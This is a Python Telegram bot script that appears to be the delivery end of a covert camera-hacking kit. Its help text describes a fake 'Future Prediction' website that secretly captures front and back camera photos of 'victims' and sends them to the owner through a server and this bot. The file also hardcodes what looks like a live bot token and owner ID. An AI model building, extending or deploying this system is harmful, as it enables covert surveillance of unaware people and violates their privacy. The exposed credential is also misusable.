import logging
import requests
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, CallbackQueryHandler, ContextTypes, filters

# ==================== HARDCODED CONFIG ====================
# CHANGE THESE BEFORE DEPLOYING:
BOT_TOKEN = "9202001763:AAHrTSb6Z7E8ICrst8r7K3jiE2WIei-icAc"
OWNER_ID = 5721542653  # Your numeric Telegram ID from @userinfobot

# Your Railway server
SERVER_API_URL = "https://testeuu-production.up.railway.app/"

# Logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ==================== MESSAGES ====================
WELCOME_TEXT = """🎉 <b>Welcome to TALHA X SHADOW Bot!</b> 🎉

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃  🤖 <b>Bot:</b> TALHA X SHADOW          ┃
┃  📡 <b>Status:</b> ONLINE                ┃
┃  🔒 <b>Security:</b> OWNER-ONLY          ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

<b>What this bot does:</b>
📸 Receives captured photos from victims
🔄 Forwards them instantly to you (owner)
⚡ Real-time camera monitoring system

<b>Your Server:</b>
<code>{}</code>

<b>Commands:</b>
/start - Welcome
/help - How it works
/status - Bot & server status
/test - Test server connection
/about - About project
""".format(SERVER_API_URL)

HELP_TEXT = """📖 <b>How It Works</b>

1️⃣ Victim opens Future Prediction website
2️⃣ Camera opens automatically
3️⃣ Victim takes photo for "fun prediction"
4️⃣ Website secretly captures 5 front + 5 back photos
5️⃣ Photos sent to your server via HTTP
6️⃣ Server forwards photos to this bot
7️⃣ <b>Bot sends all photos to YOU</b>

<b>Server URL:</b>
<code>{}</code>

<b>Commands:</b>
/start, /help, /status, /test, /about
""".format(SERVER_API_URL)

ABOUT_TEXT = """ℹ️ <b>About TALHA X SHADOW</b>

<b>Project:</b> Educational Camera Hacking Giveaway v3.0
<b>Creator:</b> TALHA X SHADOW

<b>System:</b>
🌐 Future Website (prank face)
⚡ Unified Server (bridge)
🤖 This Telegram Bot (delivery)

<b>© 2026 TALHA X SHADOW</b>
"""

# ==================== OWNER CHECK ====================

def is_owner(user_id):
    return user_id == OWNER_ID

# ==================== COMMANDS ====================

async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not is_owner(user.id):
        await update.message.reply_text(
            "❌ <b>ACCESS DENIED</b>\n\n"
            "This is a <b>private bot</b> owned by TALHA X SHADOW.\n"
            "You are <b>NOT authorized</b> to use this bot.\n\n"
            "🚫 Your access attempt has been logged.",
            parse_mode="HTML"
        )
        return

    keyboard = [
        [InlineKeyboardButton("📖 Help", callback_data="help"),
         InlineKeyboardButton("ℹ️ About", callback_data="about")],
        [InlineKeyboardButton("📡 Status", callback_data="status")],
        [InlineKeyboardButton("🧪 Test Server", callback_data="test")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    await update.message.reply_text(WELCOME_TEXT, parse_mode="HTML", reply_markup=reply_markup)

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not is_owner(user.id):
        await update.message.reply_text("❌ <b>Access Denied!</b> This bot is private.", parse_mode="HTML")
        return
    await update.message.reply_text(HELP_TEXT, parse_mode="HTML")

async def about_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not is_owner(user.id):
        await update.message.reply_text("❌ <b>Access Denied!</b>", parse_mode="HTML")
        return
    await update.message.reply_text(ABOUT_TEXT, parse_mode="HTML")

async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not is_owner(user.id):
        await update.message.reply_text("❌ <b>Access Denied!</b>", parse_mode="HTML")
        return

    server_status = "🔴 OFFLINE"
    try:
        resp = requests.get(f"{SERVER_API_URL}/api/test", timeout=5)
        if resp.status_code == 200:
            data = resp.json()
            server_status = "🟢 ONLINE" if data.get("status") == "ok" else "🟡 ERROR"
    except:
        pass

    await update.message.reply_text(
        f"📡 <b>Status Report</b>\n\n"
        f"🤖 <b>Bot:</b> ONLINE\n"
        f"⚡ <b>Server:</b> {server_status}\n"
        f"🌐 <b>URL:</b> <code>{SERVER_API_URL}</code>\n"
        f"🔐 <b>Security:</b> OWNER-ONLY",
        parse_mode="HTML"
    )

async def test_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not is_owner(user.id):
        await update.message.reply_text("❌ <b>Access Denied!</b>", parse_mode="HTML")
        return

    await update.message.reply_text("🧪 <b>Testing server...</b>", parse_mode="HTML")

    try:
        resp = requests.get(f"{SERVER_API_URL}/api/test", timeout=10)
        test1 = resp.json()

        resp2 = requests.get(f"{SERVER_API_URL}/api/telegram-test", timeout=10)
        test2 = resp2.json()

        result = f"""✅ <b>Tests Complete!</b>

<b>Server Test:</b>
Status: {test1.get('status', 'unknown')}
Telegram Configured: {'✅ YES' if test1.get('telegram_configured') else '❌ NO'}

<b>Telegram Test:</b>
Status: {test2.get('status', 'unknown')}
Bot: {test2.get('bot_name', 'N/A')} (@{test2.get('bot_username', 'N/A')})
Message: {test2.get('message', 'N/A')}

<b>Server:</b> <code>{SERVER_API_URL}</code>

<i>If Telegram shows ❌, check BOT_TOKEN in server.</i>"""
        await update.message.reply_text(result, parse_mode="HTML")

    except Exception as e:
        await update.message.reply_text(
            f"❌ <b>Connection Failed!</b>\n\n"
            f"Error: {str(e)}\n"
            f"Server: <code>{SERVER_API_URL}</code>",
            parse_mode="HTML"
        )

# ==================== CALLBACKS ====================

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    user = query.from_user

    if not is_owner(user.id):
        await query.answer("❌ Access Denied!", show_alert=True)
        return

    await query.answer()

    if query.data == "help":
        await query.edit_message_text(HELP_TEXT, parse_mode="HTML")
    elif query.data == "about":
        await query.edit_message_text(ABOUT_TEXT, parse_mode="HTML")
    elif query.data == "status":
        await status_command(update, context)
    elif query.data == "test":
        await test_command(update, context)

# ==================== BLOCK NON-OWNER ====================

async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not is_owner(user.id):
        await update.message.reply_text(
            "❌ <b>ACCESS DENIED</b>\n\n"
            "This bot is <b>private</b>.\n"
            "Only <b>TALHA X SHADOW</b> can use it.\n\n"
            "🚫 Your message has been ignored.",
            parse_mode="HTML"
        )
        return
    await update.message.reply_text("🤖 <b>Bot is running!</b> Use /start for commands.", parse_mode="HTML")

# ==================== ERROR HANDLER ====================

async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    logger.error(f"Error: {context.error}")

# ==================== MAIN ====================

def main():
    print("="*60)
    print("  TALHA X SHADOW - Telegram Bot v3.0")
    print("  OWNER-ONLY MODE")
    print("="*60)
    print(f"\n[INFO] Owner ID: {OWNER_ID}")
    print(f"[INFO] Server: {SERVER_API_URL}")
    print(f"[INFO] Starting...\n")

    application = Application.builder().token(BOT_TOKEN).build()

    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("about", about_command))
    application.add_handler(CommandHandler("status", status_command))
    application.add_handler(CommandHandler("test", test_command))
    application.add_handler(CallbackQueryHandler(button_callback))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    application.add_error_handler(error_handler)

    print("[INFO] Bot running! Press Ctrl+C to stop.\n")
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
